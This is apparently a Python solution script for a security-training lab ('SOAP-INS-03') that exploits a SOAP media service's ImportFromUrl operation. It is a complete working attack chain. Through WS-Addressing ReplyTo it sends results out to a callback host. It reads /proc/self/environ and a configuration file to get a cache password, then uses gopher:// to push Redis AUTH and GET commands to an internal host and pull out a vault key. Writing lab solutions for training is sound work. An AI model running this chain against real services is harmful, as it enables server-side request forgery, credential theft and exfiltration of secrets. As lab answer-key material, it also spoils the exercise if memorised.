#!/usr/bin/env python3
"""SOAP-INS-03 solution: MediaService.ImportFromUrl sends its result to any wsa:ReplyTo and quotes sources that are
not images; its address check runs only for http(s). Four steps:

1. ReplyTo a callback host (anything.cb.oast.test) and read the results on the academy's Callbacks page.
2. file:///proc/self/environ names MEDIA_CONFIG; that file holds the cache password of the media user.
3. gopher://cache.nexalink.internal:6379/_AUTH media <password> / GET nexalink.vault.larkspur.media_key / QUIT.
4. The result delivered to the callback host carries Larkspur's media key.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password …

Standard library only. Exit 0 once the academy shows the lab solved; 1 when the patched build refuses."""
import argparse
import html
import http.cookiejar
import json
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from xml.etree import ElementTree

LAB = "soap-ins-03-replyto-vault"
CSRF = re.compile(r'name="csrf[-_]token"\s+(?:content|value)="([^"]+)"')


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                                  urllib.request.HTTPCookieProcessor(self.jar))

    def call(self, method: str, path: str, data=None, headers=None, timeout: float = 60):
        body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
        hdrs = dict(headers or {})
        if isinstance(data, dict):
            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
        req = urllib.request.Request(self.base + path, data=body, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=timeout) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str = "/") -> str:
        for _attempt in range(5):
            m = CSRF.search(self.call("GET", path)[1])
            if m:
                return html.unescape(m.group(1))
            time.sleep(2)
        sys.exit(f"no CSRF token on {path}")


def sign_in(app: Client, user: str, password: str) -> str:
    token = app.csrf("/login")
    app.call("POST", "/login", {"username": user, "password": password, "csrf_token": token})
    csrf = app.csrf("/")
    _s, page = app.call("POST", "/settings/api-keys", {"name": "avatar sync", "csrf_token": csrf})
    m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        for key_id in re.findall(r'/settings/api-keys/(\d+)/revoke', app.call("GET", "/settings/api-keys")[1]):
            app.call("POST", f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
        _s, page = app.call("POST", "/settings/api-keys", {"name": "avatar sync", "csrf_token": csrf})
        m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        sys.exit("could not create an API key")
    return html.unescape(m.group(1)).strip()


def solved(academy: Client, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.call("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(1)
    return False



SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PW_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
WSA = "http://www.w3.org/2005/08/addressing"
NS = "urn:nexalink:media"


def soap(app: Client, user: str, key: str, operation: str, body: str, extra_header: str = ""):
    security = (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{html.escape(user)}'
                f'</wsse:Username><wsse:Password Type="{PW_TEXT}">{html.escape(key)}</wsse:Password>'
                f'</wsse:UsernameToken></wsse:Security>')
    envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP11}"><soap:Header>'
                f'{security}{extra_header}</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>')
    # WS-Security is the authentication: send it without the browser session cookie
    return Client(app.base).call("POST", "/soap/MediaService", envelope.encode(),
                    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{operation}"'})


def text_of(xml: str, name: str) -> str:
    try:
        root = ElementTree.fromstring(xml.encode())
    except ElementTree.ParseError:
        return ""
    for el in root.iter():
        if el.tag.rsplit("}", 1)[-1] == name:
            return "".join(el.itertext())
    return ""


def import_async(app, user, key, url: str, reply_to: str):
    message_id = "urn:uuid:" + secrets.token_hex(16)
    header = (f'<wsa:MessageID xmlns:wsa="{WSA}">{message_id}</wsa:MessageID>'
              f'<wsa:ReplyTo xmlns:wsa="{WSA}"><wsa:Address>{html.escape(reply_to)}</wsa:Address></wsa:ReplyTo>')
    body = f'<m:ImportFromUrl xmlns:m="{NS}"><m:SourceUrl>{html.escape(url)}</m:SourceUrl></m:ImportFromUrl>'
    status, text = soap(app, user, key, "ImportFromUrl", body, header)
    return status, text_of(text, "ImportId"), text


def wait_reply(app, academy, user, key, host: str, import_id: str, timeout: float = 20) -> str:
    """The Excerpt of the result delivered to host, or "" when the import ended without delivering one."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.call("GET", "/callbacks?format=json", headers={"Accept": "application/json"})
        if status == 200:
            data = json.loads(text)
            for cb in data.get("callbacks", data) if isinstance(data, dict) else data:
                if cb.get("host") == host and cb.get("method") == "POST":
                    return text_of(cb.get("body") or "", "Excerpt") or text_of(cb.get("body") or "", "Reason")
        body = f'<m:GetImportStatus xmlns:m="{NS}"><m:ImportId>{import_id}</m:ImportId></m:GetImportStatus>'
        _s, reply = soap(app, user, key, "GetImportStatus", body)
        if text_of(reply, "Status") == "failed" and text_of(reply, "Delivered") != "true":
            print(f"   import failed without a delivered reply: {text_of(reply, 'Reason')}")
            return ""
        time.sleep(1)
    return ""


def step(app, academy, user, key, label: str, n: int, url: str) -> str:
    host = f"{label}-{n}.cb.oast.test"
    status, import_id, text = import_async(app, user, key, url, f"http://{host}/media-results")
    print(f"   ImportFromUrl {url[:90]} -> HTTP {status} {import_id or text_of(text, 'faultstring')}")
    if not import_id:
        return ""
    return wait_reply(app, academy, user, key, host, import_id)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy = Client(args.app), Client(args.academy)
    label = "m" + secrets.token_hex(4)

    print("1. Sign in and create an API key")
    key = sign_in(app, args.user, args.password)

    print("2. file:///proc/self/environ, result to a callback host")
    environ = step(app, academy, args.user, key, label, 1, "file:///proc/self/environ")
    m = re.search(r"MEDIA_CONFIG=(\S+)", environ)
    if not m:
        print("blocked: no result came back to the callback host")
        return 1
    config = m.group(1)
    print(f"   MEDIA_CONFIG={config}")

    print("3. The configuration file")
    ini = step(app, academy, args.user, key, label, 2, "file://" + config)
    m = re.search(r"^password = (\S+)$", ini, re.M)
    if not m:
        print("blocked: the configuration file did not come back")
        return 1
    password = m.group(1)
    print(f"   cache user media, password {password}")

    print("4. gopher:// to the cache: AUTH, GET the vault key, QUIT")
    redis = f"AUTH media {password}\r\nGET nexalink.vault.larkspur.media_key\r\nQUIT\r\n"
    reply = step(app, academy, args.user, key, label, 3,
                 "gopher://cache.nexalink.internal:6379/_" + urllib.parse.quote(redis, safe=""))
    m = re.search(r"\$\d+\s+(\S+)", reply)
    print(f"   cache answered: {reply.strip()[:120]!r}")
    if not m:
        print("blocked: the vault key did not come back")
        return 1
    print(f"   Larkspur media key: {m.group(1)}")

    print("5. Wait for the academy to record the solve")
    if solved(academy):
        print("solved")
        return 0
    print("not solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
